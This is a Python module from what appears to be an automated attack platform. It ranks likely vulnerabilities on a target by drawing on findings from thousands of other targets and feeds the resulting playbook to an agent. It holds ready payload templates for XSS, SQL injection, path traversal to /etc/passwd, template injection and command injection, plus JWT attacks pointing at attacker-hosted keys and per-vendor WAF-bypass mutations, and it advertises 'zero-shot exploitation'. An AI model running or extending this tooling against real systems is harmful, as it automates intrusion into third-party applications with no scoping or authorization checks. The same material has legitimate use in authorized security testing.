"""
Cross-Target Pattern Transfer Engine
=====================================

Impossible-for-humans capability: transfers vulnerability knowledge across
thousands of targets by querying the VAULT Knowledge Graph for structurally
similar targets, retrieving validated findings from matching tech stacks,
and producing a ranked playbook with Bayesian confidence scores.

Example output:
    "47 targets with Express+MongoDB+Cloudflare had IDOR at /api/v*/users/{id},
     use this payload class. Confidence: 0.83 (seen 47x, success_rate 0.72,
     tech_similarity 0.91)"

Design invariants:
  - Degrades gracefully: returns empty playbook if Neo4j / Postgres unavailable.
  - No ORM imports — uses VAULT KG and experience replay interfaces only.
  - Payload adaptation uses deterministic mutation strategies (no LLM call).
  - Bandit priors update in-memory; persisted to Redis when available.
  - Thread-safe: all mutable state is per-instance.
"""

from __future__ import annotations

import hashlib
import json
import logging
import math
import os
import re
import time
from dataclasses import dataclass, field
from typing import Any, Dict, List, Optional, Tuple

logger = logging.getLogger(__name__)

# ---------------------------------------------------------------------------
# Feature flag
# ---------------------------------------------------------------------------

PATTERN_TRANSFER_ENABLED = os.getenv(
    "VEXT_PATTERN_TRANSFER_ENABLED", "true"
).lower() in ("true", "1", "yes")

# ---------------------------------------------------------------------------
# Data structures
# ---------------------------------------------------------------------------


@dataclass
class TransferPattern:
    """A vulnerability pattern transferable across targets."""

    vuln_type: str = ""               # e.g. "idor", "xss_reflected", "sqli_union"
    endpoint_pattern: str = ""         # regex-like, e.g. "/api/v*/users/{id}"
    payload_class: str = ""            # e.g. "union_select", "polyglot_xss"
    defense_context: str = ""          # e.g. "cloudflare", "mod_security"
    tech_context: List[str] = field(default_factory=list)
    times_seen: int = 0
    success_rate: float = 0.0
    transfer_confidence: float = 0.0
    source_targets: int = 0           # distinct targets this was found on
    most_effective_technique: str = ""
    description: str = ""

    def to_dict(self) -> Dict[str, Any]:
        return {
            "vuln_type": self.vuln_type,
            "endpoint_pattern": self.endpoint_pattern,
            "payload_class": self.payload_class,
            "defense_context": self.defense_context,
            "tech_context": self.tech_context,
            "times_seen": self.times_seen,
            "success_rate": self.success_rate,
            "transfer_confidence": self.transfer_confidence,
            "source_targets": self.source_targets,
            "most_effective_technique": self.most_effective_technique,
            "description": self.description,
        }


@dataclass
class TransferPlaybook:
    """A complete playbook of transferable patterns for a target."""

    target_url: str = ""
    tech_stack: Dict[str, str] = field(default_factory=dict)
    waf_type: str = ""
    patterns: List[TransferPattern] = field(default_factory=list)
    total_corpus_targets: int = 0
    matching_targets: int = 0
    tech_similarity: float = 0.0
    generated_at: float = field(default_factory=time.time)

    def to_dict(self) -> Dict[str, Any]:
        return {
            "target_url": self.target_url,
            "tech_stack": self.tech_stack,
            "waf_type": self.waf_type,
            "patterns": [p.to_dict() for p in self.patterns],
            "total_corpus_targets": self.total_corpus_targets,
            "matching_targets": self.matching_targets,
            "tech_similarity": self.tech_similarity,
            "generated_at": self.generated_at,
        }

    def format_for_agent_prompt(self, max_chars: int = 4000) -> str:
        """Format playbook as a compact text block for agent prompts."""
        if not self.patterns:
            return ""

        lines = [
            "=== CROSS-TARGET PATTERN TRANSFER PLAYBOOK ===",
            f"Matching {self.matching_targets}/{self.total_corpus_targets} targets "
            f"with {self.tech_similarity:.0%} tech similarity.",
            f"WAF: {self.waf_type or 'unknown'}",
            "",
        ]
        current_len = sum(len(l) + 1 for l in lines)

        for i, p in enumerate(self.patterns, 1):
            block = (
                f"[{i}] {p.vuln_type.upper()} — confidence {p.transfer_confidence:.0%} "
                f"(seen {p.times_seen}x on {p.source_targets} targets, "
                f"{p.success_rate:.0%} success)\n"
                f"    Endpoint: {p.endpoint_pattern}\n"
                f"    Payload class: {p.payload_class}\n"
            )
            if p.defense_context and p.defense_context != "none":
                block += f"    Defense: {p.defense_context}\n"
            if p.most_effective_technique:
                block += f"    Best technique: {p.most_effective_technique}\n"
            if p.description:
                block += f"    Insight: {p.description[:200]}\n"

            if current_len + len(block) > max_chars:
                lines.append(f"... ({len(self.patterns) - i + 1} more patterns truncated)")
                break
            lines.append(block)
            current_len += len(block)

        return "\n".join(lines)


# ---------------------------------------------------------------------------
# Mutation strategies for payload adaptation
# ---------------------------------------------------------------------------

# WAF-specific encoding mutations
_WAF_MUTATIONS: Dict[str, List[Dict[str, str]]] = {
    "cloudflare": [
        {"name": "double_url_encode", "transform": "url_encode_twice"},
        {"name": "unicode_bypass", "transform": "unicode_normalization"},
        {"name": "case_variation", "transform": "mixed_case"},
        {"name": "chunked_encoding", "transform": "chunk_payload"},
        {"name": "null_byte_inject", "transform": "null_byte_prefix"},
    ],
    "akamai": [
        {"name": "parameter_pollution", "transform": "hpp"},
        {"name": "json_content_type", "transform": "json_wrap"},
        {"name": "multipart_boundary", "transform": "multipart_smuggle"},
        {"name": "tab_substitution", "transform": "whitespace_variant"},
    ],
    "aws_waf": [
        {"name": "comment_injection", "transform": "sql_comment_bypass"},
        {"name": "header_smuggle", "transform": "transfer_encoding_variant"},
        {"name": "unicode_escape", "transform": "unicode_escape_sequence"},
    ],
    "mod_security": [
        {"name": "crs_bypass_v3", "transform": "paranoia_level_evasion"},
        {"name": "request_line_fold", "transform": "http_line_folding"},
        {"name": "charset_mismatch", "transform": "charset_confusion"},
    ],
    "imperva": [
        {"name": "websocket_upgrade", "transform": "ws_upgrade_smuggle"},
        {"name": "json_depth", "transform": "deep_nesting"},
        {"name": "fragment_reassembly", "transform": "fragment_payload"},
    ],
}

# Payload class to abstract mutation template
_PAYLOAD_TEMPLATES: Dict[str, Dict[str, Any]] = {
    "xss_injection": {
        "base": "<img src=x onerror={callback}>",
        "variants": [
            "<svg onload={callback}>",
            "<details open ontoggle={callback}>",
            "javascript:void({callback})",
            "<math><mtext><table><mglyph><svg><mtext><textarea><path d=\"{callback}\">",
        ],
    },
    "sql_injection": {
        "base": "' OR 1=1--",
        "variants": [
            "' UNION SELECT NULL,{columns}--",
            "1; WAITFOR DELAY '0:0:5'--",
            "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))--",
            "1' AND (SELECT SLEEP(5))#",
        ],
    },
    "path_traversal": {
        "base": "../../../etc/passwd",
        "variants": [
            "....//....//....//etc/passwd",
            "..%252f..%252f..%252fetc/passwd",
            "..%c0%af..%c0%af..%c0%afetc/passwd",
            "/proc/self/environ",
        ],
    },
    "template_injection": {
        "base": "{{7*7}}",
        "variants": [
            "${7*7}",
            "#{7*7}",
            "<%= 7*7 %>",
            "{{config.__class__.__init__.__globals__}}",
        ],
    },
    "command_injection": {
        "base": "; id",
        "variants": [
            "| id",
            "`id`",
            "$(id)",
            "%0aid",
            "\nid\n",
        ],
    },
    "jwt_attack": {
        "base": "alg:none",
        "variants": [
            "alg:HS256_with_public_key",
            "kid:../../../dev/null",
            "jku:attacker_jwks_url",
            "x5u:attacker_cert_url",
        ],
    },
}


# ---------------------------------------------------------------------------
# Jaccard similarity
# ---------------------------------------------------------------------------

def _jaccard_index(set_a: set, set_b: set) -> float:
    """Jaccard similarity between two sets."""
    if not set_a and not set_b:
        return 0.0
    intersection = set_a & set_b
    union = set_a | set_b
    return len(intersection) / len(union) if union else 0.0


def _tech_stack_to_set(tech_stack: Dict[str, str]) -> set:
    """Normalize tech stack dict to a set of lowercase software names."""
    result = set()
    for key, val in tech_stack.items():
        if val:
            result.add(val.lower().strip())
        if key:
            result.add(key.lower().strip())
    return result


# ---------------------------------------------------------------------------
# Bayesian confidence computation
# ---------------------------------------------------------------------------

def _bayesian_transfer_confidence(
    times_seen: int,
    success_rate: float,
    tech_similarity: float,
    waf_match: bool = False,
    prior_alpha: float = 1.0,
    prior_beta: float = 1.0,
) -> float:
    """
    Compute Bayesian confidence that a pattern transfers to the target.

    Uses a Beta-Binomial model:
      - prior: Beta(alpha, beta) — uniform by default
      - likelihood: Binomial with observed success_rate and times_seen
      - tech_similarity: Jaccard index weight [0, 1]
      - waf_match: bonus if same WAF type

    Returns posterior mean * tech_similarity weight in [0, 1].
    """
    # Posterior parameters for Beta-Binomial
    successes = int(times_seen * success_rate)
    failures = times_seen - successes

    posterior_alpha = prior_alpha + successes
    posterior_beta = prior_beta + failures

    # Posterior mean (probability the pattern succeeds)
    posterior_mean = posterior_alpha / (posterior_alpha + posterior_beta)

    # Confidence interval width — narrower = more confident
    # Using approximate 95% CI width as uncertainty penalty
    variance = (posterior_alpha * posterior_beta) / (
        (posterior_alpha + posterior_beta) ** 2 * (posterior_alpha + posterior_beta + 1)
    )
    ci_width = 2 * 1.96 * math.sqrt(variance) if variance > 0 else 1.0

    # Certainty factor: 1 - normalized CI width
    certainty = max(0.0, 1.0 - ci_width)

    # Tech similarity weight (primary transfer signal)
    tech_weight = 0.4 + 0.6 * tech_similarity  # floor at 0.4 for any match

    # WAF match bonus
    waf_bonus = 0.1 if waf_match else 0.0

    # Combined confidence
    confidence = posterior_mean * certainty * tech_weight + waf_bonus

    return min(1.0, max(0.0, confidence))


# ---------------------------------------------------------------------------
# Pattern Transfer Engine
# ---------------------------------------------------------------------------


class PatternTransferEngine:
    """
    Cross-target pattern transfer engine.

    Queries the VAULT Knowledge Graph for structurally similar targets,
    retrieves validated findings from matching tech stacks, and produces
    a ranked playbook with Bayesian confidence scores.

    This enables zero-shot exploitation: before testing a single endpoint,
    the agent already knows what vulnerability classes are most likely and
    which payload classes to try first.
    """

    def __init__(
        self,
        vault_kg=None,
        vault_vector=None,
        vault_replay=None,
        redis_client=None,
    ):
        """
        Parameters
        ----------
        vault_kg : VaultKnowledgeGraph, optional
            Neo4j knowledge graph interface.
        vault_vector : VaultVectorStore, optional
            pgvector semantic search.
        vault_replay : ExperienceReplayBuffer, optional
            Past attack chain storage.
        redis_client : redis.Redis, optional
            For caching and bandit prior persistence.
        """
        self._kg = vault_kg
        self._vector = vault_vector
        self._replay = vault_replay
        self._redis = redis_client

        # In-memory bandit priors: pattern_key -> (alpha, beta)
        self._bandit_priors: Dict[str, Tuple[float, float]] = {}

        # Load cached priors from Redis if available
        self._load_bandit_priors()

    # =========================================================================
    # Public API
    # =========================================================================

    def generate_transfer_playbook(
        self,
        target_url: str,
        tech_stack: Dict[str, str],
        waf_type: str = "",
    ) -> TransferPlaybook:
        """
        Generate a ranked playbook of transferable vulnerability patterns.

        Queries VAULT KG for targets with similar tech stacks, aggregates
        their findings by vulnerability type and endpoint pattern, computes
        Bayesian transfer confidence, and returns ranked patterns.

        Parameters
        ----------
        target_url : str
            The target to generate the playbook for.
        tech_stack : dict
            Detected tech stack, e.g. {"framework": "express", "db": "mongodb"}.
        waf_type : str
            Detected WAF type, e.g. "cloudflare".

        Returns
        -------
        TransferPlaybook with ranked patterns and confidence scores.
        """
        if not PATTERN_TRANSFER_ENABLED:
            logger.debug("Pattern transfer disabled")
            return TransferPlaybook(target_url=target_url, tech_stack=tech_stack, waf_type=waf_type)

        playbook = TransferPlaybook(
            target_url=target_url,
            tech_stack=tech_stack,
            waf_type=waf_type,
        )

        target_techs = _tech_stack_to_set(tech_stack)

        # ── Step 1: Find similar targets from KG ──────────────────────────
        similar_targets = []
        if self._kg:
            try:
                similar_targets = self._kg.query_similar_targets(tech_stack)
                playbook.matching_targets = len(similar_targets)
            except Exception as exc:
                logger.warning("KG similar targets query failed: %s", exc)

        # ── Step 2: Get vulnerability stats by tech stack ──────────────────
        vuln_stats = []
        if self._kg and target_techs:
            try:
                vuln_stats = self._kg.query_vuln_stats_by_stack(list(target_techs))
            except Exception as exc:
                logger.warning("KG vuln stats query failed: %s", exc)

        # ── Step 3: Get effective techniques for this tech/WAF combo ───────
        effective_techniques = []
        if self._kg:
            try:
                effective_techniques = self._kg.query_effective_techniques(
                    tech_stack, waf_type=waf_type or None,
                )
            except Exception as exc:
                logger.warning("KG effective techniques query failed: %s", exc)

        # ── Step 4: Get experience replay data for similar profiles ────────
        replay_experiences = []
        if self._replay:
            try:
                target_profile = {
                    "tech_stack": tech_stack,
                    "waf_type": waf_type,
                }
                replay_experiences = self._replay.replay_best(
                    target_profile=target_profile,
                    top_k=10,
                )
            except Exception as exc:
                logger.warning("Experience replay query failed: %s", exc)

        # ── Step 5: Compute tech similarity ────────────────────────────────
        max_similarity = 0.0
        for st in similar_targets:
            shared = st.get("shared_tech_count", 0)
            total_techs = max(len(target_techs), 1)
            similarity = shared / total_techs
            max_similarity = max(max_similarity, similarity)
        playbook.tech_similarity = max_similarity

        # ── Step 6: Build transfer patterns ────────────────────────────────
        patterns: List[TransferPattern] = []

        # From vuln stats (most reliable — aggregated across many targets)
        for stat in vuln_stats:
            vt = stat.get("vuln_type", "")
            if not vt:
                continue

            pattern_key = f"{vt}:{':'.join(sorted(target_techs))}"
            alpha, beta = self._bandit_priors.get(pattern_key, (1.0, 1.0))

            finding_count = stat.get("finding_count", 0)
            target_count = stat.get("target_count", 0)
            success_rate = finding_count / max(target_count * 3, 1)  # conservative estimate
            success_rate = min(success_rate, 1.0)

            confidence = _bayesian_transfer_confidence(
                times_seen=finding_count,
                success_rate=success_rate,
                tech_similarity=max_similarity,
                waf_match=bool(waf_type),
                prior_alpha=alpha,
                prior_beta=beta,
            )

            # Infer endpoint pattern from vuln type
            endpoint_pattern = _infer_endpoint_pattern(vt)
            payload_class = _infer_payload_class(vt)

            patterns.append(TransferPattern(
                vuln_type=vt,
                endpoint_pattern=endpoint_pattern,
                payload_class=payload_class,
                defense_context=waf_type or "unknown",
                tech_context=sorted(target_techs),
                times_seen=finding_count,
                success_rate=success_rate,
                transfer_confidence=confidence,
                source_targets=target_count,
                most_effective_technique=stat.get("most_effective_technique", ""),
                description=(
                    f"{target_count} targets with {'+'.join(sorted(target_techs)[:3])} "
                    f"had {vt} ({finding_count} findings, "
                    f"{stat.get('avg_severity', 'MEDIUM')} avg severity)"
                ),
            ))

        # From effective techniques (add technique-specific patterns)
        technique_map: Dict[str, str] = {}
        for et in effective_techniques:
            tech_name = et.get("technique", "")
            if tech_name:
                technique_map[tech_name] = tech_name

        # From experience replay (add battle-tested attack chains)
        for exp in replay_experiences:
            chain = exp.get("attack_chain", [])
            if not chain:
                continue

            # Extract the successful tools from the chain
            successful_tools = [
                step.get("tool", "") for step in chain
                if step.get("success", False)
            ]
            if not successful_tools:
                continue

            # Create a pattern from the replay experience
            replay_vt = "replay_chain"
            for step in chain:
                tool = step.get("tool", "").lower()
                if "sqlmap" in tool:
                    replay_vt = "sqli"
                elif "dalfox" in tool or "xss" in tool:
                    replay_vt = "xss"
                elif "nuclei" in tool:
                    replay_vt = "known_vuln"
                elif "ssrf" in tool:
                    replay_vt = "ssrf"

            patterns.append(TransferPattern(
                vuln_type=replay_vt,
                endpoint_pattern="",
                payload_class=_infer_payload_class(replay_vt),
                defense_context=waf_type or "unknown",
                tech_context=sorted(target_techs),
                times_seen=1,
                success_rate=1.0 if exp.get("outcome") == "success" else 0.5,
                transfer_confidence=max_similarity * 0.8,  # replay is less certain
                source_targets=1,
                most_effective_technique=" -> ".join(successful_tools[:3]),
                description=f"Proven chain: {' -> '.join(successful_tools[:5])} "
                            f"(reward={exp.get('reward', 0):.1f})",
            ))

        # ── Step 7: Deduplicate and rank ───────────────────────────────────
        seen_types: Dict[str, int] = {}
        deduped: List[TransferPattern] = []
        for p in patterns:
            key = f"{p.vuln_type}:{p.endpoint_pattern}"
            if key in seen_types:
                # Merge: keep the one with higher confidence
                idx = seen_types[key]
                if p.transfer_confidence > deduped[idx].transfer_confidence:
                    deduped[idx] = p
            else:
                seen_types[key] = len(deduped)
                deduped.append(p)

        # Sort by transfer_confidence * times_seen (battle-tested + confident first)
        deduped.sort(
            key=lambda p: p.transfer_confidence * math.log1p(p.times_seen),
            reverse=True,
        )

        playbook.patterns = deduped[:30]  # cap at 30 patterns
        playbook.total_corpus_targets = sum(
            p.source_targets for p in deduped[:30]
        )

        logger.info(
            "Transfer playbook generated: %d patterns for %s (tech_sim=%.2f, "
            "matching=%d targets)",
            len(playbook.patterns), target_url, max_similarity,
            playbook.matching_targets,
        )

        return playbook

    def compute_transfer_confidence(
        self,
        pattern: TransferPattern,
        target_tech: Dict[str, str],
    ) -> float:
        """
        Compute Bayesian confidence that a pattern transfers to a specific target.

        Parameters
        ----------
        pattern : TransferPattern
        target_tech : dict
            Target's detected tech stack.

        Returns
        -------
        float in [0, 1] — probability the pattern is exploitable on target.
        """
        target_techs = _tech_stack_to_set(target_tech)
        pattern_techs = set(pattern.tech_context)

        tech_sim = _jaccard_index(target_techs, pattern_techs)

        pattern_key = f"{pattern.vuln_type}:{':'.join(sorted(target_techs))}"
        alpha, beta = self._bandit_priors.get(pattern_key, (1.0, 1.0))

        return _bayesian_transfer_confidence(
            times_seen=pattern.times_seen,
            success_rate=pattern.success_rate,
            tech_similarity=tech_sim,
            waf_match=bool(pattern.defense_context and pattern.defense_context != "unknown"),
            prior_alpha=alpha,
            prior_beta=beta,
        )

    def adapt_payload_to_target(
        self,
        pattern: TransferPattern,
        target_context: Dict[str, Any],
    ) -> List[Dict[str, Any]]:
        """
        Adapt an abstract payload pattern to a specific target's WAF/encoding.

        Uses deterministic mutation strategies based on WAF type and payload class.
        Returns a ranked list of concrete payload variants.

        Parameters
        ----------
        pattern : TransferPattern
            The abstract pattern to adapt.
        target_context : dict
            Must contain 'waf_type' and optionally 'encoding', 'content_type'.

        Returns
        -------
        List of dicts with 'payload', 'mutation', 'priority' keys.
        """
        waf = (target_context.get("waf_type") or pattern.defense_context or "").lower()
        payload_class = pattern.payload_class

        # Get base payload templates
        templates = _PAYLOAD_TEMPLATES.get(payload_class, {})
        base = templates.get("base", "")
        variants = templates.get("variants", [])

        if not base and not variants:
            # Unknown payload class — return generic probe
            return [{
                "payload": f"{{probe_{pattern.vuln_type}}}",
                "mutation": "generic",
                "priority": 0.5,
            }]

        # Get WAF-specific mutations
        waf_mutations = _WAF_MUTATIONS.get(waf, [])

        adapted: List[Dict[str, Any]] = []

        # Priority 1: base payload with WAF mutations
        for mutation in waf_mutations:
            adapted.append({
                "payload": base,
                "mutation": mutation["name"],
                "transform": mutation["transform"],
                "priority": 0.9,
            })

        # Priority 2: variant payloads (no mutation)
        for i, variant in enumerate(variants):
            adapted.append({
                "payload": variant,
                "mutation": "variant",
                "priority": 0.7 - (i * 0.05),
            })

        # Priority 3: variant payloads with WAF mutations
        for variant in variants[:2]:  # top 2 variants only to avoid explosion
            for mutation in waf_mutations[:2]:
                adapted.append({
                    "payload": variant,
                    "mutation": f"{mutation['name']}+variant",
                    "transform": mutation["transform"],
                    "priority": 0.6,
                })

        # Sort by priority
        adapted.sort(key=lambda x: x["priority"], reverse=True)

        return adapted[:20]  # cap at 20 variants

    def update_on_result(
        self,
        pattern: TransferPattern,
        success: bool,
    ) -> None:
        """
        Update bandit priors after testing a transferred pattern.

        Uses Beta-Binomial update:
          success -> alpha += 1
          failure -> beta += 1

        Parameters
        ----------
        pattern : TransferPattern
        success : bool
        """
        target_techs = set(pattern.tech_context)
        pattern_key = f"{pattern.vuln_type}:{':'.join(sorted(target_techs))}"

        alpha, beta = self._bandit_priors.get(pattern_key, (1.0, 1.0))
        if success:
            alpha += 1.0
        else:
            beta += 1.0
        self._bandit_priors[pattern_key] = (alpha, beta)

        # Persist to Redis
        self._save_bandit_prior(pattern_key, alpha, beta)

        logger.debug(
            "Bandit update: %s -> alpha=%.1f beta=%.1f (success=%s)",
            pattern_key, alpha, beta, success,
        )

    # =========================================================================
    # Internal helpers
    # =========================================================================

    def _load_bandit_priors(self) -> None:
        """Load cached bandit priors from Redis."""
        if not self._redis:
            return
        try:
            raw = self._redis.get("pattern_transfer:bandit_priors")
            if raw:
                data = json.loads(raw)
                for key, (alpha, beta) in data.items():
                    self._bandit_priors[key] = (float(alpha), float(beta))
                logger.info(
                    "Loaded %d bandit priors from Redis", len(self._bandit_priors)
                )
        except Exception as exc:
            logger.debug("Failed to load bandit priors from Redis: %s", exc)

    def _save_bandit_prior(self, key: str, alpha: float, beta: float) -> None:
        """Save a single bandit prior to Redis."""
        if not self._redis:
            return
        try:
            # Update the full dict atomically
            raw = self._redis.get("pattern_transfer:bandit_priors")
            data = json.loads(raw) if raw else {}
            data[key] = [alpha, beta]
            self._redis.set(
                "pattern_transfer:bandit_priors",
                json.dumps(data),
                ex=86400 * 30,  # 30 day TTL
            )
        except Exception as exc:
            logger.debug("Failed to save bandit prior to Redis: %s", exc)


# ---------------------------------------------------------------------------
# Inference helpers
# ---------------------------------------------------------------------------


def _infer_endpoint_pattern(vuln_type: str) -> str:
    """Infer likely endpoint pattern from vulnerability type."""
    vt = vuln_type.lower()
    patterns = {
        "idor": "/api/v*/users/{id}",
        "sqli": "/api/v*/search?q={input}",
        "xss": "/api/v*/render?template={input}",
        "xss_reflected": "/search?q={input}",
        "xss_stored": "/api/v*/comments",
        "ssrf": "/api/v*/fetch?url={input}",
        "ssti": "/api/v*/template/preview",
        "lfi": "/api/v*/file?path={input}",
        "rce": "/api/v*/exec",
        "path_traversal": "/api/v*/download?file={input}",
        "open_redirect": "/redirect?url={input}",
        "csrf": "/api/v*/account/settings",
        "jwt": "/api/v*/auth/token",
        "broken_auth": "/api/v*/login",
        "mass_assignment": "/api/v*/users/{id}",
        "rate_limit": "/api/v*/login",
        "info_disclosure": "/api/v*/debug",
    }
    for key, pattern in patterns.items():
        if key in vt:
            return pattern
    return "/api/v*/{resource}"


def _infer_payload_class(vuln_type: str) -> str:
    """Infer payload class from vulnerability type."""
    vt = vuln_type.lower()
    mapping = {
        "sqli": "sql_injection",
        "sql_injection": "sql_injection",
        "xss": "xss_injection",
        "ssti": "template_injection",
        "template_injection": "template_injection",
        "lfi": "path_traversal",
        "path_traversal": "path_traversal",
        "rce": "command_injection",
        "command_injection": "command_injection",
        "jwt": "jwt_attack",
        "crlf": "crlf_injection",
    }
    for key, cls in mapping.items():
        if key in vt:
            return cls
    return "custom"
